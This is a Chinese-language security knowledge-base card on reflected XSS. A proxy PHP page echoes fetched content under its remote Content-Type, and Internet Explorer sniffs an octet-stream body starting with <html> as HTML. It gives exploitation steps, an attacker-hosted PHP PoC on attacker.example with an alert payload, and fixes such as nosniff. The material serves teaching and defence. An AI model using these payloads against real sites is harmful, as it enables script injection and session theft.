---
id: web-generic-xss-ie-mime-sniff-octet-stream-html
title: IE 内容嗅探把 application/octet-stream 的响应当 HTML 渲染：响应体前 256 字节以 <html> 开头即执行内联脚本，绕过“按远程 Content-Type 白名单回传”的抓取回显页
type: scenario
domain: web
path: web/generic/xss
technique: ie-mime-sniff-octet-stream-html-xss
tags:
- xss
- ie
- mime-sniffing
- content-type
- octet-stream
- html
- reflected-xss
- proxy
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:41+08:00'
  notes: 已对照原文核对：curl 抓取按远程 Content-Type 白名单回传、被注释的 nosniff、octet-stream + <html> 嗅探 payload 与 256 字节判定均与原文一致
url: /docs/web/generic/xss/web-generic-xss-ie-mime-sniff-octet-stream-html/
draft: false
kb_aliases:
- IE MIME 嗅探 XSS
- application/octet-stream XSS
- octet-stream HTML 嗅探
- IE content sniffing
- MIME sniffing octet-stream
- 浏览器内容嗅探 XSS
---

## 一句话结论

代理/抓取型 PHP 页用 curl 取 `url` 内容，只在该响应的 `Content-Type` 落在 `$mime` 数组（含 `application/octet-stream`、`image/png` 等）时才把它当响应头输出并 `echo` 内容——代码里的 `X-Content-Type-Options: nosniff` 被注释。攻击者让被抓取的 URL 返回 `Content-Type: application/octet-stream`，正文 `<html><script>alert(document.domain)</script></html>`：IE 会对这种含糊类型做内容嗅探，看到响应体前 256 字节以 `<html>` 开头就按 `text/html` 渲染，脚本在目标源执行。

## 原理

- **端点**：`$ch = curl_init($_GET["url"]); curl_exec($ch); $mime = array("application/octet-stream", ..., "image/png","image/jpeg","image/gif"); if (in_array(curl_getinfo($ch, CURLINFO_CONTENT_TYPE), $mime)) { header("Content-Type:".curl_getinfo($ch, CURLINFO_CONTENT_TYPE)); echo curl_exec($ch); }`（代码里 `//header("X-Content-Type-Options: nosniff");` 被注释掉）。
- **白名单没挡住**：`application/octet-stream` 在 `$mime` 数组里，响应头被原样设成 `Content-Type: application/octet-stream`。按常规认知浏览器只会下载，但 IE 会嗅探。
- **IE 内容嗅探**：原文指出，有些服务器返回的 Content-Type 不准确或不明确时，IE 为了兼容会把响应体**前 256 个字节**与已知文件头比较来猜类型——**若开头是 `<html>`，就判为 `text/html`** 并按 HTML 渲染执行。
- **为什么选 octet-stream**：这是“未知二进制”的兜底类型，浏览器做内容嗅探的概率最高（原文引 fox-it 的 “MIME sniffing feature or vulnerability”）。
- **效果**：脚本在目标域的响应里执行，等同反射型 XSS。

## 触发条件

- 目标有“抓取 `url` 内容并按远程 Content-Type 回传”的代理/预览功能（否则直接打开攻击页不在目标源）。
- 回传的 `Content-Type` 为 `application/octet-stream`（或同样含糊、可被嗅探的类型）。
- 响应缺 `X-Content-Type-Options: nosniff`（被注释或未设）。
- 受害者使用 IE（会做内容嗅探）。
- 攻击者能让被抓取的 URL 返回 `application/octet-stream` + HTML 正文。

## 利用步骤

1. 找接收 `url` 参数、抓取内容并回传其 Content-Type 的端点。
2. 攻击者服务器放 `12.php`：`<?php header("Content-Type: application/octet-stream"); ?><html><script>alert(document.domain)</script></html>`。
3. 在 IE 中打开 `target.example/xss12.php?url=http://attacker.example/12.php`。
4. 观察 `alert(document.domain)`；再换实际载荷。

## PoC

```php
<?php // attacker.example/12.php
header("Content-Type: application/octet-stream");
?>
<html><script>alert(document.domain)</script></html>
```

```text
http://target.example/xss12.php?url=http://attacker.example/12.php
```

响应（示意）：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

<html><script>alert(document.domain)</script></html>
```

## 变体与关联

- 变体：`image/png`、`text/plain` 等类型在会嗅探的旧浏览器上也可能被当 HTML（参见 `[[web-generic-file-upload-mime-sniffing-text-plain-ie-html-xss]]`、`[[web-generic-file-upload-ie-edge-content-sniffing-special-ext-xss]]`）；本卡是代理回传远程 Content-Type 的场景，无需上传。
- 相关：`[[web-generic-xss-content-sniff-first-byte-magic-mime]]` 是**服务端**（Apache Magic MIME 等）按首字节嗅探回 `text/html`；本卡是**客户端 IE** 按前 256 字节嗅探 `octet-stream`，机制不同（一个改响应头，一个浏览器自行猜）。
- 边界：加 `X-Content-Type-Options: nosniff`、白名单只允许安全的 text/image 类型、Chromium/Firefox 不再对 octet-stream 做 HTML 嗅探。

## 检测与防御

- 修复：回传响应强制加 `X-Content-Type-Options: nosniff`；不要按远程 Content-Type 回传（固定 `text/plain` 或 `application/octet-stream` 并附下载头）；不要回显抓取到的内容。
- 抓取类功能隔离到无 Cookie 的沙箱域名。
- 检测：`url` 参数指向的主机返回 octet-stream/HTML；响应体含 `<html`/`<script`。
